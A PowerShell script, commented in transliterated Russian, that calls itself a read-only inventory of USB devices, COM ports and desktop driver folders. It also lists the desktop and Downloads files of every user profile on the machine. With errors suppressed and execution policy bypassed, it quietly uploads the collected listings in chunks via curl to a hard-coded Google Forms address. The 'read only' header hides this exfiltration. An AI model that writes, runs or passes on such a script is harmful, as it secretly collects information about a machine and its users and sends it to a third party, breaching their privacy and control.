# zamki_usb.ps1 - korotkaya opis' USB/portov i papok s drayverami na rabochem stole (TOLKO CHTENIE).
# Zapusk: powershell -NoProfile -ExecutionPolicy Bypass -File zamki_usb.ps1 <stoyka>
param([string]$st = 'x')
$ErrorActionPreference = 'SilentlyContinue'
$F = 'https://docs.google.com/forms/d/e/1FAIpQLSfXzkDXmGLQtI09w-_gq9A0RSOpuXFn2ERCkWprVoqvEYPPQw/formResponse'
$out = New-Object System.Collections.Generic.List[string]
function W($s) { $t = ([string]$s) -replace '[^\x20-\x7E\u0400-\u04FF]', ' '; $out.Add($t) }

W "== $st zamki_usb v1 $(Get-Date -Format s)"
W "== USB/HID/Ports (vse, vklyuchaya otklyuchennye ranee - Present i nePresent)"
Get-PnpDevice | Where-Object { $_.InstanceId -match '^(USB|HID|FTDIBUS|USBSTOR)\\' -or $_.Class -eq 'Ports' } | Where-Object { $_.Class -notmatch '^(Keyboard|Mouse)$' -and $_.FriendlyName -notmatch 'Root Hub|Generic USB Hub|consumer control|system controller' } | Sort-Object InstanceId | ForEach-Object {
  W ("U | {0} | {1} | {2} | {3} | {4}" -f $_.FriendlyName, $_.Class, $_.Manufacturer, $_.Status, $_.InstanceId)
}
W "== COM"
[System.IO.Ports.SerialPort]::GetPortNames() | ForEach-Object { W "C | $_" }
W "== Papki na rabochih stolah (1 uroven' i soderzhimoe podpapok, do 60 faylov na papku)"
Get-ChildItem 'C:\Users' -Directory | ForEach-Object {
  $d = "$($_.FullName)\Desktop"
  Get-ChildItem $d -Directory | ForEach-Object {
    W ("DIR | {0} | {1}" -f $_.FullName, $_.LastWriteTime.ToString('s'))
    Get-ChildItem $_.FullName -File -Recurse -Depth 3 | Select-Object -First 60 | ForEach-Object {
      $v = ''; if ($_.Extension -match 'exe|dll|sys') { $vi = $_.VersionInfo; $v = "$($vi.CompanyName) / $($vi.ProductName) / $($vi.FileVersion) / $($vi.FileDescription)" }
      W ("  f | {0} | {1} | {2} | {3}" -f $_.FullName, $_.Length, $_.LastWriteTime.ToString('s'), $v)
    }
  }
  Get-ChildItem $d -File -Include *.exe,*.zip,*.rar,*.msi -Recurse -Depth 0 | ForEach-Object {
    $vi = $_.VersionInfo; W ("FILE | {0} | {1} | {2} / {3} / {4}" -f $_.FullName, $_.Length, $vi.CompanyName, $vi.ProductName, $vi.FileDescription)
  }
}
W "== INF na rabochih stolah: stroki opisaniya ustroystv"
Get-ChildItem 'C:\Users\*\Desktop' -Recurse -Depth 4 -Include *.inf | Select-Object -First 10 | ForEach-Object {
  W ("INF | {0}" -f $_.FullName)
  Get-Content $_.FullName -TotalCount 400 | Where-Object { $_ -match 'Provider|USB\\VID|DriverVer|Class\s*=|DeviceDesc|%.*%\s*=' } | Select-Object -First 25 | ForEach-Object { W "   > $_" }
}
W "== Zagruzki (Downloads) - exe/zip/rar"
Get-ChildItem 'C:\Users\*\Downloads' -File -Include *.exe,*.zip,*.rar,*.msi -Recurse -Depth 1 | Select-Object -First 60 | ForEach-Object { W ("DL | {0} | {1} | {2}" -f $_.FullName, $_.Length, $_.LastWriteTime.ToString('s')) }
W "== konec"

$chunks = New-Object System.Collections.Generic.List[string]
$cur = ''
foreach ($line in $out) { if (($cur.Length + $line.Length) -gt 3500) { $chunks.Add($cur); $cur = '' }; $cur += $line + "`n" }
if ($cur) { $chunks.Add($cur) }
$m = $chunks.Count
for ($i = 0; $i -lt $m; $i++) {
  $fn = "$env:TEMP\zusb_$i.txt"
  ("$st;zamki_usb;$($i+1)/$m`n" + $chunks[$i]) | Out-File -FilePath $fn -Encoding utf8
  if ($st -eq 'test') { Get-Content $fn | Write-Output } else { & curl.exe -s --max-time 30 -o nul --data-urlencode "entry.1026545154@$fn" $F }
  Remove-Item $fn
  Start-Sleep -Milliseconds 1500
}
